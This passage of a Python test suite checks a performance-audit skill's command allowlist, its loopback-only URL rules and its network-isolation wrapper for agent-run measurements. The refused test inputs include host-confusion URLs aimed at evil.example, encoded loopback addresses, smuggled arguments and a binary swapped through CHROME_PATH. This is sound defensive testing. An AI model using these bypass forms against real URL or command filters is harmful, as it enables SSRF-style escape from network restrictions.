            f"hyperfine -p '{fetch} pnpm run build' 'pnpm run build'",
            "GOPROXY=off go test ./...",
            "GOPROXY=off GONOPROXY=github.com go test ./...",
            "GOPROXY=off GONOPROXY=none GONOPROXY=github.com go test ./...",
            "GONOPROXY=none GOPROXY=off GONOPROXY=github.com go test ./...",
            "GONOPROXY=none go test ./...",
            "GOPROXY=off GONOPROXY=none env -i go test ./...",
            "hyperfine -N 'GOPROXY=off go test ./...'",
        ):
            with self.subTest(command):
                self.assertTrue(checks.measurement_refusals(command))
        for command in (
            f"{fetch} pnpm start",
            "pnpm_config_verify_deps_before_run=false pnpm_config_pm_on_fail=ignore pnpm start",
            f'{fetch} pnpm -C "$B/perf/<build>" run build',
            f"{fetch} pnpm exec lighthouse http://127.0.0.1:3000/",
            f"env -i PATH=$PATH {fetch} pnpm start",
            f"hyperfine -p '{fetch} pnpm run build' '{fetch} pnpm start'",
            "GOPROXY=off GONOPROXY=none go test ./...",
            "GONOPROXY=none GOPROXY=off go build -o $B/bin/app ./cmd/app",
            "env -i PATH=$PATH HOME=$B/home GOPROXY=off GONOPROXY=none go test ./...",
            "hyperfine -N 'GOPROXY=off GONOPROXY=none go test ./...'",
            "GOTOOLCHAIN=local go test -mod=vendor ./...",
        ):
            with self.subTest(command):
                self.assertEqual(checks.measurement_refusals(command), [])

    def test_a_version_command_needs_the_same_no_fetch_settings(self):
        # A packageManager, rust-toolchain or go.mod toolchain line in the repo
        # makes even the version command download; other tools keep the shortcut.
        fetch = "pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false"
        for command in (
            "pnpm --version",
            'cd "$B/perf/x"; pnpm --version',
            'hyperfine "pnpm --version"',
            "pnpm exec pnpm --version",
            "pnpm_config_pm_on_fail=ignore pnpm --version",
            "cargo --version",
            "RUSTUP_AUTO_INSTALL=1 cargo --version",
            'hyperfine "cargo --version"',
            "go version",
            "GOPROXY=off go version",
            "GONOPROXY=none go version",
            "GOTOOLCHAIN=auto go version",
            'hyperfine "go version"',
            "go --version",
        ):
            with self.subTest(command):
                self.assertTrue(checks.measurement_refusals(command))
        for command in (
            f"{fetch} pnpm --version",
            f'cd "$B/perf/x"; {fetch} pnpm --version',
            f"hyperfine '{fetch} pnpm --version'",
            f"{fetch} pnpm exec pnpm --version",
            "RUSTUP_AUTO_INSTALL=0 cargo --version",
            "hyperfine 'RUSTUP_AUTO_INSTALL=0 cargo --version'",
            "GOTOOLCHAIN=local go version",
            "GOPROXY=off GONOPROXY=none go version",
            "hyperfine 'GOTOOLCHAIN=local go version'",
            "node --version",
            "python3 --version",
            "lighthouse --version",
        ):
            with self.subTest(command):
                self.assertEqual(checks.measurement_refusals(command), [])

    def test_a_hyperfine_option_with_a_bad_value_names_the_value(self):
        cases = (
            ("hyperfine -r abc 'node a.js'", "hyperfine -r takes a number, not abc"),
            (
                "hyperfine --export-json -x 'node a.js'",
                "hyperfine --export-json takes a file, not -x",
            ),
            ("hyperfine -Z 1 'node a.js'", "the hyperfine option -Z is not listed"),
        )
        for command, want in cases:
            with self.subTest(command):
                (reason,) = checks.measurement_refusals(command)
                self.assertIn(want, reason)
        self.assertEqual(checks.measurement_refusals("hyperfine -r 5 'node a.js'"), [])

    def test_a_url_with_a_backslash_has_no_host(self):
        url = "http://evil.example\\@127.0.0.1/"
        self.assertIsNone(checks.url_host(url))
        self.assertEqual(checks.command_hosts(f"curl '{url}'"), [None])
        self.assertTrue(checks.non_local_hosts(f"```sh\ncurl '{url}'\n```\n"))
        self.assertTrue(checks.validate_measurement(record(target=url)))

    def test_every_allowlist_entry_has_a_rule(self):
        # The tools that can fetch themselves need their settings even to print
        # a version; `go` prints it with `go version`.
        version = {
            "pnpm": "pnpm_config_pm_on_fail=ignore "
            "pnpm_config_verify_deps_before_run=false pnpm --version",
            "cargo": "RUSTUP_AUTO_INSTALL=0 cargo --version",
            "go": "GOTOOLCHAIN=local go version",
        }
        for key in checks.MEASUREMENT_ALLOWLIST:
            name = "python3" if key == "python" else key
            with self.subTest(key):
                self.assertEqual(
                    checks.measurement_refusals(version.get(key, f"{name} --version")),
                    [],
                )
                self.assertTrue(checks.measurement_refusals(f"{name} --not-listed"))
        self.assertLessEqual(checks.PNPM_BINS, set(checks.MEASUREMENT_ALLOWLIST))

    def test_a_large_input_is_judged_quickly(self):
        inputs = (
            "a " * 50000,
            "node a.js " + "--x=1 " * 20000,
            "lighthouse http://127.0.0.1/ --chrome-flags='"
            + "--headless " * 20000
            + "x'",
            "`" * 30000 + "x",
            "<" * 20000 + "a" * 20000,
            "; " * 30000,
            "2>" * 30000,
            "node a.js " + "1 > x " * 20000,
            "curl " + "http://127.0.0.1/ " * 20000,
            "<a>" * 30000,
            "CHROME_PATH=/usr/" + "a/" * 30000 + "x lighthouse http://127.0.0.1/",
            "'" * 50001,
            "curl http://127.0.0.1:" + "9" * 50000,
        )
        started = time.monotonic()
        for big in inputs:
            checks.local_only_problems(
                f"## Run\n\n```sh\n{big}\n```\nRun `{big[:2000]}` and {big}\n"
            )
        self.assertLess(time.monotonic() - started, 5)

    def test_a_line_over_the_length_cap_is_refused_unread(self):
        command = "node a.js " + "x" * checks.MAX_COMMAND
        self.assertTrue(checks.measurement_refusals(command))
        self.assertEqual(checks.measurement_refusals("node a.js " + "x" * 100), [])

    def test_a_number_is_a_file_descriptor_only_when_it_touches_the_operator(self):
        url = "http://127.0.0.1/"
        for extra in (
            "example.sh",
            "1572395042",
            "0x5db8d822",
            "2130706433",
            "intranet",
        ):
            with self.subTest(extra):
                self.assertTrue(
                    checks.measurement_refusals(f"curl -m 2 > /dev/null {extra} {url}")
                )
                self.assertTrue(
                    checks.measurement_refusals(f"curl -m 2 >/dev/null {extra} {url}")
                )
        for command in (
            "pnpm -C 2 >/dev/null dlx start",
            "pnpm -C 2 > /dev/null dlx start",
            "CHROME_PATH=/opt/homebrew/bin/wget lighthouse http://127.0.0.1/",
            "curl http://2130706433/",
            "curl http://0x7f000001/",
            "curl http://0x7f.0.0.1/",
        ):
            with self.subTest(command):
                self.assertTrue(checks.measurement_refusals(command))
        for command in (
            "curl -m 2 http://127.0.0.1/ 2> /dev/null",
            "curl -m 2 > /dev/null http://127.0.0.1/",
            "node a.js 1 > /dev/null",
            "sleep 2 > /dev/null",
            "node a.js 2>&1",
        ):
            with self.subTest(command):
                self.assertEqual(checks.measurement_refusals(command), [])

    def test_a_placeholder_at_the_edge_of_a_word_is_refused_where_a_tool_reads_it(
        self,
    ):
        for command in REFUSED_ROUND2[
            "a placeholder the shell would read as redirections"
        ]:
            with self.subTest(command):
                self.assertTrue(checks.measurement_refusals(command))
        for command in (
            'pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm -C "$B/perf/<build>" start',
            "pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm -C $B/perf/<build>/app start",
            'CHROME_PATH="<chromium binary>" lighthouse http://127.0.0.1/',
            "curl http://127.0.0.1:<port>/",
            "node <probe folder>/probe.js --url http://127.0.0.1:<port>/ --out <file>",
            "cd $B/perf/<build> && pnpm_config_pm_on_fail=ignore pnpm_config_verify_deps_before_run=false pnpm start &",
        ):
            with self.subTest(command):
                self.assertEqual(checks.measurement_refusals(command), [])
        text = (HERE / "playbook.md").read_text(encoding="utf-8")
        # Setup commands are not on the allowlist; none may fail on a placeholder.
        for command in checks.commands_of(text):
            with self.subTest(command):
                for reason in checks.measurement_refusals(command):
                    self.assertNotIn("starts or ends its word", reason)

    def test_a_loopback_url_has_one_shape(self):
        allowed = (
            "http://127.0.0.1/",
            "https://localhost:8443/",
            "http://127.255.255.254/x",
            "http://[::1]:8080/x?y=1#z",
            "http://localhost",
            "http://127.0.0.1:<port>/",
        )
        refused = (
            "http://2130706433/",
            "http://0x7f000001/",
            "http://0x7f.0.0.1/",
            "http://0177.0.0.1/",
            "http://127.0.0.01/",
            "http://127.1/",
            "http://127.0.0.256/",
            "http://[::ffff:127.0.0.1]/",
            "http://[0:0:0:0:0:0:0:1]/",
            "http://[::1%25lo0]/",
            "http://app.localhost/",
            "http://localhost./",
            "http://127.0.0.1./",
            "http://LOCALHOST/",
            "HTTP://127.0.0.1/",
            "http://127.0.0.1@evil.example/",
            "http://127.0.0.1:99999999/",
            "http://１２７.0.0.1/",
            "127.0.0.1",
            "localhost:3000",
            "//127.0.0.1/",
        )
        for url in allowed:
            with self.subTest(url):
                self.assertEqual(checks.measurement_refusals(f"curl '{url}'"), [])
        for url in refused:
            with self.subTest(url):
                self.assertTrue(checks.measurement_refusals(f"curl '{url}'"))
                self.assertTrue(checks.measurement_refusals(f"lighthouse '{url}'"))

    def test_chrome_path_names_a_chrome_binary(self):
        refused = [
            c
            for c in REFUSED_ROUND2[
                "an environment value that names a binary or a host"
            ]
            if c.startswith("CHROME_PATH")
        ]
        allowed = [c for c in ALLOWED_ROUND2 if c.startswith("CHROME_PATH")]
        self.assertGreaterEqual(len(refused), 15)
        self.assertEqual(len(allowed), 8)
        for command in refused:
            with self.subTest(command):
                self.assertTrue(checks.measurement_refusals(command))
        for command in allowed:
            with self.subTest(command):
                self.assertEqual(checks.measurement_refusals(command), [])

    def test_the_doc_commands_outside_setup_are_all_allowed_and_setup_still_fetches(
        self,
    ):
        # The skill prescribes only allowlisted commands outside Setup (the Stop
        # rule); Setup's installs are not on the allowlist and stay in Setup.
        refused_in_setup: list[str] = []
        for name in ("playbook.md", "SKILL.md"):
            text = (HERE / name).read_text(encoding="utf-8")
            setup, rest = checks.split_setup(text)
            with self.subTest(name):
                self.assertEqual(
                    [
                        c
                        for c in checks.commands_of(rest)
                        if checks.measurement_refusals(c)
                    ],
                    [],
                )
            refused_in_setup += [
                c for c in checks.commands_of(setup) if checks.measurement_refusals(c)
            ]
        for needle in ("pnpm view", " add ", "playwright install", " install "):
            with self.subTest(needle):
                self.assertTrue(any(needle in f" {c} " for c in refused_in_setup))


class IsolationRuleTests(unittest.TestCase):
    """The rules checks.py applies to run-time isolation (#827)."""

    @staticmethod
    def measure(command: str) -> list[str]:
        return checks.local_only_problems(f"## Measure\n\n```sh\n{command}\n```\n")

    # (command, a problem is reported outside Setup)
    CASES = (
        ("node a.js", True),
        ("lighthouse http://127.0.0.1:3000/ --quiet", True),
        ("curl -s http://127.0.0.1:3000/", True),
        ('hyperfine "node a.js"', True),
        (f"{RUN} node a.js", False),
        (f'{RUN} env -i PATH="$PATH" HOME="$B/home" timeout 60 node a.js', False),
        (f"{RUN} lighthouse http://127.0.0.1:3000/ --quiet", False),
        (f'{RUN} hyperfine "node a.js"', False),
        (f"{RUN} node server.js > $B/perf/server.log 2>&1 &", False),
        (f"{RUN} env GOPROXY=off GONOPROXY=none go test ./...", False),
        # cd, sleep, kill and wait are the shell's, not what the wrapper runs.
        (f"{RUN} wait", True),
        (f"{RUN} kill $!", True),
        (f"{RUN} sleep 2", True),
        (f"{RUN} cd $B/perf", True),
        # An assignment counts at the very start or as an `env` argument only.
        (f"timeout 60 CI=1 {RUN} node a.js", True),
        (f"time CI=1 {RUN} node a.js", True),
        (f"nice CI=1 {RUN} node a.js", True),
        (f"nice -n 5 CI=1 {RUN} node a.js", True),
        (f"{RUN} time CI=1 node a.js", True),
        (f"{RUN} nice CI=1 node a.js", True),
        (f"{RUN} env timeout 60 CI=1 node a.js", True),
        (f"CI=1 timeout 60 {RUN} node a.js", False),
        (f"{RUN} timeout 60 env CI=1 node a.js", False),
        (f"{RUN} env -i PATH=$PATH CI=1 timeout 60 node a.js", False),
        # `run` execs its arguments as given: a bare assignment would be the program.
        (f"{RUN} GOPROXY=off GONOPROXY=none go test ./...", True),
        (f"{RUN} timeout 60 CI=1 node a.js", True),
        (f"{RUN} env -i PATH=$PATH CI=1 node a.js", False),
        (f"CI=1 {RUN} node a.js", False),
        ('python3 "$CLAUDE_SKILL_DIR/isolate.py" run $B/net -- node a.js', False),
        ('python3 "${CLAUDE_SKILL_DIR}/isolate.py" start $B/net', False),
        ('python3 "${CLAUDE_SKILL_DIR}/isolate.py" probe $B/net', False),
        ('python3 "${CLAUDE_SKILL_DIR}/isolate.py" stop $B/net', False),
        ("cd $B/perf/x", False),
        ("sleep 2", False),
        ("kill $!", False),
        ("wait", False),
        # Only the segments that are wrapped are covered.
        (f"{RUN} node a.js && node b.js", True),
        (f"{RUN} node a.js ; curl http://127.0.0.1:1/", True),
        (f"{RUN} node a.js & node b.js", True),
        (f"{RUN} node a.js | node b.js", True),
        (f"cd x && {RUN} node a.js", False),
        (f"{RUN} node a.js & sleep 1 ; kill $!", False),
        # Not the wrapper: another session, no `--`, nothing after it, another
        # script, another subcommand, nested.
        ('python3 "${CLAUDE_SKILL_DIR}/isolate.py" run $B/other -- node a.js', True),
        ('python3 "${CLAUDE_SKILL_DIR}/isolate.py" run $B/net node a.js', True),
        ('python3 "${CLAUDE_SKILL_DIR}/isolate.py" run $B/net --', True),
        ('python3 "${CLAUDE_SKILL_DIR}/other.py" run $B/net -- node a.js', True),
        ('python3 "${CLAUDE_SKILL_DIR}/isolate.py" status $B/net', True),
        ('python3 "${CLAUDE_SKILL_DIR}/isolate.py" start $B/other', True),
        ('python3 "${CLAUDE_SKILL_DIR}/isolate.py" start $B/net extra', True),
        (f"{RUN} {RUN} node a.js", True),
        # `start`, `probe` and `stop` take no part in the wrapper's own command.
        (f"pnpm_config_pm_on_fail=ignore pnpm exec {RUN} node a.js", True),
        (
            'pnpm_config_pm_on_fail=ignore pnpm exec python3 "${CLAUDE_SKILL_DIR}/isolate.py" start $B/net',
            True,
        ),
    )

    def test_a_command_outside_setup_runs_under_isolate_run_or_is_one_of_the_exempt(
        self,
    ):
        for command, refused in self.CASES:
            with self.subTest(command):
                self.assertEqual(bool(self.measure(command)), refused)

    def test_a_missing_wrapper_is_named_as_that_and_not_as_an_allowlist_gap(self):
        (problem,) = self.measure("node a.js")
        self.assertIn(checks.ISOLATION_ADVICE, problem)
        self.assertNotIn(checks.ALLOWLIST_ADVICE, problem)
        self.assertTrue(problem.startswith("node a.js: "))

    def test_the_wrapper_does_not_widen_the_allowlist(self):
        for command in (
            "pip install x",
            "node a.js && git fetch origin",
            "NPM_CONFIG_REGISTRY=http://127.0.0.1:1/ node a.js",
            "GOFLAGS=-mod=mod go test ./...",
            "pnpm start",
            "pnpm_config_pm_on_fail=ignore pnpm start",
            "cargo bench --offline",
            "go test ./...",
            "node $(echo a.js)",
            "curl http://127.0.0.1:1/ http://example.com/",
        ):
            with self.subTest(command):
                body = f"env {command}" if checks._ASSIGN.match(command) else command
                problems = self.measure(f"{RUN} {body}")
                self.assertTrue(problems)
                self.assertTrue(
                    any(
                        checks.ALLOWLIST_ADVICE in p or "example.com" in p
                        for p in problems
                    )
                )

    def test_the_wrapper_is_not_needed_in_setup_and_does_nothing_there(self):
        for command in ("pnpm install", f"{RUN} pnpm install"):
            with self.subTest(command):
                doc = f"## Setup\n\n```sh\n{command}\n```\n"
                self.assertEqual(checks.local_only_problems(doc), [])

    def test_the_allowlist_alone_does_not_ask_for_the_wrapper(self):
        self.assertEqual(checks.measurement_refusals("node a.js"), [])
        self.assertTrue(
            checks.measurement_refusals("node a.js", require_isolation=True)
        )
        self.assertEqual(
            checks.measurement_refusals(f"{RUN} node a.js", require_isolation=True), []
        )

    def test_the_playbook_starts_the_session_and_wraps_its_measured_commands(self):
        text = (HERE / "playbook.md").read_text(encoding="utf-8")
        setup, rest = checks.split_setup(text)
        commands = checks.commands_of(rest)
        for sub in ("start", "probe", "stop"):
            with self.subTest(sub):
                self.assertTrue(
                    any(f'isolate.py" {sub} $B/net' in c for c in commands), sub
                )
        # The pre-flight, the app, every Lighthouse run and the evaluation.
        for needle in ("probe.js", "lighthouse http", "start &", "checks.py"):
            with self.subTest(needle):
                wrapped = [c for c in commands if needle in c]
                self.assertTrue(wrapped)
                self.assertTrue(
                    all(c.startswith(RUN.removesuffix(" --")) for c in wrapped), wrapped
                )
        self.assertEqual(checks.local_only_problems(text), [])
        self.assertEqual(
            [c for c in checks.commands_of(setup) if "isolate.py" in c], []
        )

    def test_the_playbook_states_the_limit_the_maintainer_accepted(self):
        text = " ".join((HERE / "playbook.md").read_text(encoding="utf-8").split())
        self.assertRegex(
            text,
            r"swallows the refusal and exits 0 is still measured, since nothing "
            r"left the machine, but no `error` is raised",
        )

    # ---- the isolation a record carries

    def test_a_lab_record_names_the_isolation_it_ran_under(self):
        base = record()
        self.assertEqual(checks.validate_measurement(base), [])
        gone = {k: v for k, v in base.items() if k != "environment"}
        cases = {
            "missing": gone,
            "empty": {**base, "environment": {}},
            "not a mapping": {**base, "environment": "netns"},
            "not a mode": {**base, "environment": {"isolation": "none"}},
            "unavailable is not a mode a measurement ran under": {
                **base,
                "environment": {"isolation": "unavailable"},
            },
        }
        for label, bad in cases.items():
            with self.subTest(label):
                problems = checks.validate_measurement(bad)
                self.assertTrue(any("environment.isolation" in p for p in problems))
        for mode in checks.ISOLATION_MODES:
            with self.subTest(mode):
                ok = {**base, "environment": {"isolation": mode}}
                self.assertEqual(checks.validate_measurement(ok), [])
        self.assertEqual(checks.ISOLATION_MODES, ("sandbox-exec", "netns"))

    def test_every_class_of_record_needs_it(self):
        for klass in checks.FLOORS:
            with self.subTest(klass):
                bad = record()
                if klass != "page-load":
                    bad = {**bad, "warmups": 3}
                del bad["environment"]
                self.assertTrue(
                    any(
                        "environment.isolation" in p
                        for p in checks.validate_measurement(bad, klass)
                    )
                )

    def test_sets_measured_under_different_isolation_are_not_compared(self):
        comp = comparison({**CLEAN, "candidate": FIVE})
        self.assertEqual(row_of(evaluate_one(comp), LAB)["outcome"], "inconclusive")
        for role in ("baseline", "baseline-repeat", "candidate"):
            with self.subTest(role):
                mixed = copy.deepcopy(comp)
                next(m for m in mixed["measurements"] if m["role"] == role)[
                    "environment"
                ] = {"isolation": "sandbox-exec"}
                with self.assertRaisesRegex(ValueError, "different isolation"):
                    evaluate_one(mixed)

    def test_a_comparison_without_the_isolation_is_refused_and_not_decided(self):
        comp = comparison({**CLEAN, "candidate": FIVE})
        del comp["measurements"][2]["environment"]
        with self.assertRaisesRegex(ValueError, "environment.isolation"):
            evaluate_one(comp)

    # ---- the probe said `unavailable`

    def unavailable(self, **over: Any) -> dict[str, Any]:
        return {
            "check_id": LAB,
            "klass": "page-load",
            "metric": "lcp_ms",
            "missing": "isolation",
            **over,
        }

    def test_with_no_isolation_the_lab_row_is_not_assessed_with_the_probes_reason(
        self,
    ):
        out = evaluate_one(
            self.unavailable(why="user namespaces are disabled on this host")
        )
        row = row_of(out, LAB)
        self.assertEqual(
            (row["status"], row["outcome"], row["evidence"]),
            ("not-assessed", "isolation-missing", []),
        )
        self.assertEqual(
            row["reason"],
            "Needs run-time network isolation: user namespaces are disabled on this host",
        )
        self.assertEqual(out["run_state"], "partial")
        self.assertEqual(out["comparisons"], [])
        self.assertEqual(
            (out["coverage"]["ran"], out["coverage"]["measured"]), (False, False)
        )
        self.assertEqual(out["areas"]["performance"]["verdict"], "not_assessed")
        self.assertEqual(
            out["areas"]["performance"]["not_assessed_reason"], row["reason"]
        )

    def test_the_reason_is_still_given_when_the_probe_gave_none(self):
        row = row_of(evaluate_one(self.unavailable()), LAB)
        self.assertEqual(row["reason"], "Needs run-time network isolation")
        self.assertEqual(row["status"], "not-assessed")

    def test_a_row_cannot_be_both_isolation_missing_and_an_error(self):
        with self.assertRaises(ValueError):
            evaluate_one(self.unavailable(error="boom"))

    def test_an_isolated_set_that_failed_is_an_error_naming_the_command(self):
        line = "isolate: pnpm start: exit 1 under loopback-only network"
        row = row_of(
            evaluate_one(
                {
                    "check_id": LAB,
                    "klass": "page-load",
                    "metric": "lcp_ms",
                    "error": line,
                }
            ),
            LAB,
        )
        self.assertEqual((row["status"], row["reason"]), ("error", line))


class CommandLineTests(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        tmp = tempfile.TemporaryDirectory()
        cls.addClassCleanup(tmp.cleanup)
        cls.root = Path(tmp.name)

    def run_cli(self, command: str, body: str, skill: Path = HERE):
        path = self.root / f"{command}.input"
        path.write_text(body, encoding="utf-8")
        return subprocess.run(
            [sys.executable, "-B", str(skill / "checks.py"), command, str(path)],
            capture_output=True,
            text=True,
            check=False,
            env={"PATH": "/usr/bin:/bin"},
        )

    def test_evaluate_prints_the_expected_result_of_a_fixture(self):
        proc = self.run_cli("evaluate", json.dumps(run_input("within-noise")))
        self.assertEqual(proc.returncode, 0, proc.stderr)
        out = json.loads(proc.stdout)
        self.assertEqual(out["run_state"], "partial")
        self.assertEqual(row_of(out, LAB)["outcome"], "inconclusive")

    def test_measurements_exits_non_zero_on_an_incomplete_record(self):
        good = {"klass": "page-load", "measurements": [record()]}
        self.assertEqual(self.run_cli("measurements", json.dumps(good)).returncode, 0)
        bad_record = record()
        del bad_record["spread"]
        proc = self.run_cli("measurements", json.dumps({"measurements": [bad_record]}))
        self.assertEqual(proc.returncode, 1)
        self.assertTrue(json.loads(proc.stdout)["problems"])

    def test_findings_exits_non_zero_on_an_unsound_finding(self):
        sound = FIXTURES["lcp-regression"]["findings_json"]
        self.assertEqual(self.run_cli("findings", json.dumps(sound)).returncode, 0)
        broken = copy.deepcopy(sound)
        broken["findings"][0]["domain"] = "ux"
        self.assertEqual(self.run_cli("findings", json.dumps(broken)).returncode, 1)

    def test_hosts_exits_non_zero_on_a_remote_host_only(self):
        ok = self.run_cli(
            "hosts", f"```sh\n{RUN} lighthouse http://127.0.0.1:1/\n```\n"
        )
        self.assertEqual(ok.returncode, 0)
        bad = self.run_cli(
            "hosts", f"```sh\n{RUN} lighthouse https://example.com/\n```\n"
        )
        self.assertEqual(bad.returncode, 1)
        self.assertIn("example.com", bad.stdout)

    def test_a_standalone_copy_runs_with_the_checkout_absent(self):
        skill = self.root / "installed" / "perf-audit"
        skill.mkdir(parents=True)
        shutil.copy(HERE / "checks.py", skill / "checks.py")
        shutil.copytree(HERE / "shared", skill / "shared")
        proc = self.run_cli("hosts", "Nothing here.\n", skill=skill)
        self.assertEqual(proc.returncode, 0, proc.stderr)

    def test_a_missing_helper_stops_the_script_naming_it(self):
        skill = self.root / "no-shared" / "perf-audit"
        skill.mkdir(parents=True)
        shutil.copy(HERE / "checks.py", skill / "checks.py")
        proc = self.run_cli("hosts", "Nothing here.\n", skill=skill)
        self.assertNotEqual(proc.returncode, 0)
        self.assertIn("status.py", proc.stderr)
        with self.assertRaises(checks.HelperNotFound):
            checks.load_helper("status.py", str(skill))


class PlaybookTests(unittest.TestCase):
    PLAYBOOK = (HERE / "playbook.md").read_text(encoding="utf-8")
    SKILL = (HERE / "SKILL.md").read_text(encoding="utf-8")

    @classmethod
    def section(cls, heading: str) -> str:
        """The text of a `## <heading>` section, up to the next one."""
        _, _, tail = cls.PLAYBOOK.partition(f"\n## {heading}\n")
        return tail.split("\n## ", 1)[0]

    @classmethod
    def table(cls, heading: str) -> list[list[str]]:
        rows = [
            [c.strip() for c in line.strip().strip("|").split("|")]
            for line in cls.section(heading).splitlines()
            if line.startswith("| ")
        ]
        return rows[2:]  # the header and its rule

    def test_the_checks_table_lists_the_fixtures_checks(self):
        ids = [re.sub(r"`", "", row[0]) for row in self.table("Checks")]
        self.assertEqual(ids, list(CATALOG))

    def test_the_floors_table_is_checks_py_floors(self):
        rows = {row[0]: row for row in self.table("Floors and noise")}
        want = {"Micro": "micro", "Request": "request", "Page load": "page-load"}
        self.assertEqual(set(rows), set(want))
        for name, klass in want.items():
            floor = rows[name][1]
            counts = [int(n) for n in re.findall(r"\d+", floor)]
            with self.subTest(klass):
                self.assertIn(checks.FLOORS[klass]["runs"], counts)
                if checks.FLOORS[klass]["warmups"] > 1:
                    self.assertIn(checks.FLOORS[klass]["warmups"], counts)
                self.assertEqual(
                    "a warm-up" in floor, checks.FLOORS[klass]["warmups"] == 1
                )
        self.assertIn(str(checks.P99_MIN_SAMPLES), rows["Request"][3])

    def test_the_metrics_table_is_checks_py_metric_vocabulary(self):
        rows = {re.sub("`", "", r[0]): r for r in self.table("Metrics")}
        self.assertEqual(list(rows), list(checks.METRICS))
        for metric, spec in checks.METRICS.items():
            _, unit, klass, threshold, _ = rows[metric]
            with self.subTest(metric):
                self.assertEqual(unit, spec["unit"])
                self.assertEqual((klass.replace(" ", "-"),), spec["klasses"])
                want = "none" if spec["threshold"] is None else str(spec["threshold"])
                self.assertEqual(threshold, want)

    def test_the_thresholds_and_severity_line_are_checks_py_constants(self):
        text = " ".join(self.PLAYBOOK.split())
        found = re.search(
            r"LCP at most ([\d.]+) s, INP at most (\d+) ms, CLS at most ([\d.]+)", text
        )
        assert found is not None
        self.assertEqual(
            checks.VITALS,
            {
                "lcp": round(float(found[1]) * 1000),
                "inp": int(found[2]),
                "cls": float(found[3]),
            },
        )
        pct = re.search(r"delta is (\d+)% or more", text)
        assert pct is not None
        self.assertEqual(int(pct[1]) / 100, checks.REL_MED)

    def test_every_reason_and_missing_kind_the_playbook_quotes_is_checks_py_s(self):
        text = " ".join(self.PLAYBOOK.split())
        known = {
            checks.INCONCLUSIVE_REASON,
            checks.NO_FIELD_REASON,
            *checks.BELOW_FLOOR_REASON.values(),
            *(reason for _, reason in checks.MISSING.values()),
        }
        quoted = [
            q.removesuffix(": <why>")
            for q in re.findall(r'"([^"]+)"', text)
            if re.match(
                r"(Inconclusive|Below the|No field|Needs dep|Needs run|Untrusted"
                r"|No base)",
                q,
            )
        ]
        self.assertTrue(quoted)
        self.assertLessEqual(set(quoted), known)
        kinds = set(re.findall(r'missing: "([a-z-]+)"', text))
        self.assertTrue(kinds)
        self.assertLessEqual(kinds, set(checks.MISSING))
        for kind in checks.MISSING:
            with self.subTest(kind):
                self.assertIn(f"`{kind}`", text)

    def test_setup_is_a_declared_section_apart_from_the_measured_commands(self):
        setup, rest = checks.split_setup(self.PLAYBOOK)
        setup_commands = checks.commands_of(setup)
        self.assertTrue(any(checks.measurement_refusals(c) for c in setup_commands))
        self.assertEqual(
            [c for c in checks.commands_of(rest) if checks.measurement_refusals(c)], []
        )
        hosts = [h for c in checks.commands_of(rest) for h in checks.command_hosts(c)]
        self.assertIn("127.0.0.1", hosts)

    def test_every_installed_tool_is_run_from_the_setup_install_directory(self):
        _, rest = checks.split_setup(self.PLAYBOOK)
        runs = [c for c in checks.commands_of(rest) if "pnpm" in c and "exec" in c]
        self.assertTrue(runs)
        for command in runs:
            with self.subTest(command):
                self.assertIn("-C $B/perf-tools", command)

    def test_the_five_things_are_defined_before_measuring(self):
        for word in ("Workload", "Oracle", "Budget", "Environment", "Uncertainty"):
            with self.subTest(word):
                self.assertRegex(self.PLAYBOOK, rf"\*\*{word}\.\*\*")

    def test_the_commands_the_playbook_asks_for_exist(self):
        named = set(re.findall(r"checks\.py\"?\s+(\w+)", self.PLAYBOOK + self.SKILL))
        self.assertTrue(named)
        self.assertLessEqual(named, {"evaluate", "measurements", "findings", "hosts"})

    def test_the_heavy_work_lease_is_named_generically(self):
        for label, text in (("playbook", self.PLAYBOOK), ("skill", self.SKILL)):
            with self.subTest(label):
                self.assertIn("heavy-work lease", text)
                self.assertNotRegex(text, r"claude-config|~/|/Users/|/home/\w")

    def test_the_streaming_adapter_is_only_mentioned_as_deferred(self):
        for label, text in (("playbook", self.PLAYBOOK), ("skill", self.SKILL)):
            with self.subTest(label):
                self.assertIn("#793", text)
                self.assertRegex(text, r"(?i)deferred")

    def test_the_skill_never_reaches_a_sibling_skill_folder_by_path(self):
        # A standalone install has no sibling folders (the #790 defect).
        for label, text in (("playbook", self.PLAYBOOK), ("skill", self.SKILL)):
            with self.subTest(label):
                self.assertNotRegex(text, r"\]\(\.\./")
                self.assertNotRegex(
                    text, r"\.\./repo-audit|skills/engineering/repo-audit"
                )

    def test_the_frontmatter_has_the_required_keys(self):
        head = self.SKILL.split("---")[1]
        self.assertRegex(head, r"(?m)^name: perf-audit$")
        self.assertRegex(head, r"(?m)^disable-model-invocation: true$")
        self.assertRegex(head, r"(?m)^description:")


# ------------------------------------------------------------ verdict gate (#851)

VERDICT_GATE = load_module("perf_verdict_gate", HERE / "shared" / "status.py")
GATE_AREAS = ("performance",)


def verdict_doc(area: str, card: dict, coverage_reason: str | None = None) -> dict:
    """A findings v2 document with one area row and its coverage row."""
    row = {
        "area": area,
        "applies": True,
        "verdict": "ready",
        "not_assessed_reason": None,
        "top_finding": None,
        **card,
    }
    cov = {
        "area": area,
        "read": True,
        "ran": False,
        "measured": False,
        "browsed": False,
        "not_assessed_reason": coverage_reason,
        "skipped_methods": [],
    }
    return {"scorecard": {"areas": [row], "packages": []}, "coverage": [cov]}


class VerdictGateTests(unittest.TestCase):
    """An area never claims readiness its own coverage does not support."""

    def test_gate_refuses_ready_with_a_gap_or_when_the_area_does_not_apply(self):
        cases = (
            ({"not_assessed_reason": "Needs X"}, None),
            ({}, "Needs X"),
            ({"applies": False}, None),
        )
        for area in GATE_AREAS:
            for verdict in ("ready", "ready_with_fixes"):
                for card, coverage in cases:
                    with self.subTest(
                        area=area, verdict=verdict, card=card, cov=coverage
                    ):
                        doc = verdict_doc(area, {"verdict": verdict, **card}, coverage)
                        self.assertEqual(len(VERDICT_GATE.verdict_problems(doc)), 1)

    def test_playbook_runs_the_gate_before_writing(self):
        playbook = (HERE / "playbook.md").read_text(encoding="utf-8")
        self.assertIn('shared/status.py" check-verdicts --require-planned', playbook)

    def test_area_verdict_passes_the_gate(self):
        import itertools

        grid = itertools.product(
            ([], ["low"], ["med"], ["blocker"]), ([], ["no tool"]), (0, 1)
        )
        for args in grid:
            verdict, why = checks.area_verdict(*args, primary=())
            with self.subTest(args=args, verdict=verdict):
                doc = verdict_doc(
                    "performance", {"verdict": verdict, "not_assessed_reason": why}, why
                )
